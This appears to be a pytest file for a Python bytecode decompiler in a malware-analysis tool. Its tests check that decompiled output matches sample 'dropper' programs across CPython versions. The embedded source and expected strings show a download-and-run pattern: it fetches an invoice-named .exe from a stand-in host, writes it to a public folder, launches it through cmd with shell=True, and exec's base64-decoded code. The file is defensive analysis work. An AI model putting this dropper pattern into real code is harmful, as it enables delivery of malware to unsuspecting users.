"""Own Python bytecode reader (pycdc replacement): any CPython 3.8–3.14,
read in pure Python without the analysing interpreter's marshal / dis."""

from __future__ import annotations

import marshal
import py_compile
import random
import sys
from pathlib import Path

from docutracex.parsers import pyc_disasm as d
from docutracex.parsers import python as pyparser

SRC = '''import urllib.request as ur
from subprocess import Popen, PIPE
URL = "http://cdn-update.example.net/invoice/factura-2026-0187.exe"
def fetch(path="C:/Users/Public/f.exe"):
    data = ur.urlopen(URL, timeout=10).read()
    with open(path, "wb") as f:
        f.write(data)
    return path
class Loader:
    def run(self, p):
        a, b = p, 1
        Popen(["cmd", "/c", "start", p], stdout=PIPE, shell=True)
for k, v in {"a": 1}.items():
    print(f"{k}={v!r}")
'''


def _ms():
    sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "scripts"))
    import make_samples
    return make_samples


def _pyc(tmp_path: Path) -> bytes:
    src = tmp_path / "m.py"
    src.write_text(SRC)
    out = tmp_path / "m.pyc"
    py_compile.compile(str(src), cfile=str(out), doraise=True)
    return out.read_bytes()


def test_foreign_version_sample_rebuilt() -> None:
    blob = _ms().pyc38_dropper()
    r = d.decompile(blob)
    assert r["version"] == "3.8" and not r["error"]
    src = r["source"]
    for want in ("import urllib.request as ur", "ur.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader:", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)", "for i in range(3):",
                 "exec(base64.b64decode('cHJpbnQoJ0ZhY3R1cmEgMjAyNi0wMTg3Jyk='))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_python27_sample_rebuilt() -> None:
    r = d.decompile(_ms().pyc27_dropper())
    assert r["version"] == "2.7" and not r["error"]
    src = r["source"]
    for want in ("import urllib2", "data = urllib2.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader(object):", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)", "for i in range(3):",
                 "exec base64.b64decode('cHJpbnQgJ0ZhY3R1cmEgMjAyNi0wMTg3Jw==')",
                 "print ('done %r %d' % (p, len(p)))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_header_sizes_and_magic() -> None:
    assert d.version_for_magic(62211) == "2.7" and d.version_for_magic(3379) == "3.6"
    assert d.version_for_magic(3394) == "3.7" and d.version_for_magic(3310) == "3.4"
    assert d.version_for_magic(3131) == "3.0" and d.version_for_magic(3180) == "3.2"
    assert d.version_for_magic(3230) == "3.3" and d.version_for_magic(3351) == "3.5"
    assert d.version_for_magic(3151) is None                                          # 3.1: no table
    assert (d.header_size("2.7"), d.header_size("3.2"), d.header_size("3.3"), d.header_size("3.6"),
            d.header_size("3.7")) == (8, 8, 12, 12, 16)


def test_python34_sample_rebuilt() -> None:
    r = d.decompile(_ms().pyc34_dropper())
    assert r["version"] == "3.4" and not r["error"]
    src = r["source"]
    for want in ("import urllib.request as ur", "data = ur.urlopen(URL, timeout=10).read()",
                 "with open(path, 'wb') as f:", "class Loader:", "def run(self, p):",
                 "Popen(['cmd', '/c', 'start', p], stdout=PIPE, shell=True)",
                 "exec(base64.b64decode('cHJpbnQoJ2luZXJ0IERvY3VUcmFjZVggc2FtcGxlJyk='))"):
        assert want in src, want
    assert "http://cdn-update.example.net/invoice/factura-2026-0187.exe" in r["strings"]


def test_current_interpreter_matches_marshal(tmp_path: Path) -> None:
    blob = _pyc(tmp_path)
    co, ver = d.load_pyc(blob)
    real = marshal.loads(blob[16:])
    assert ver == f"{sys.version_info[0]}.{sys.version_info[1]}"
    assert co.names == list(real.co_names) and co.code == real.co_code
    src = d.pseudo_source(co, ver)
    for want in ("import urllib.request as ur", "from subprocess import Popen", "def fetch(path='C:/Users/Public/f.exe'):",
                 "for k, v in {'a': 1}.items():", "print(f'{k}={v!r}')"):
        assert want in src, want


def test_recover_pyc_uses_own_reader(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(pyparser, "_decompile", lambda _p: "")
    info: dict = {}
    code, kind, ver = pyparser.recover_pyc(tmp_path / "x.pyc", _ms().pyc38_dropper(), info)
    assert kind == "disassembled" and ver.startswith("3.8") and "Popen(" in code
    assert info["own"]["version"] == "3.8"
    hits = {h["rule"] for h in pyparser.static_hits(code)}
    assert hits, "behaviour rules must match the rebuilt calls"


def test_pycdc_comparison(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setattr(pyparser, "_decompile", lambda _p: "import os\nos.system('x')\nPopen(['cmd'])\n")
    info: dict = {}
    pyparser.recover_pyc(tmp_path / "x.pyc", _ms().pyc38_dropper(), info)
    c = info["pycdc_compare"]
    assert "os.system(" in c["only_pycdc"] and "Popen(" not in c["only_pycdc"]
    assert "ur.urlopen(" in c["only_docutracex"]


def test_hostile_bytes_never_raise() -> None:
    rnd = random.Random(187)
    for blob in (_ms().pyc38_dropper(), _ms().pyc27_dropper()):
        for _ in range(500):
            b = bytearray(blob)
            for _ in range(rnd.randint(1, 8)):
                b[rnd.randrange(8, len(b))] = rnd.randrange(256)
            d.decompile(bytes(b))
    assert d.decompile(b"\x00" * 40)["error"]
    assert d.version_for_magic(3413) == "3.8" and d.version_for_magic(3571) == "3.13"
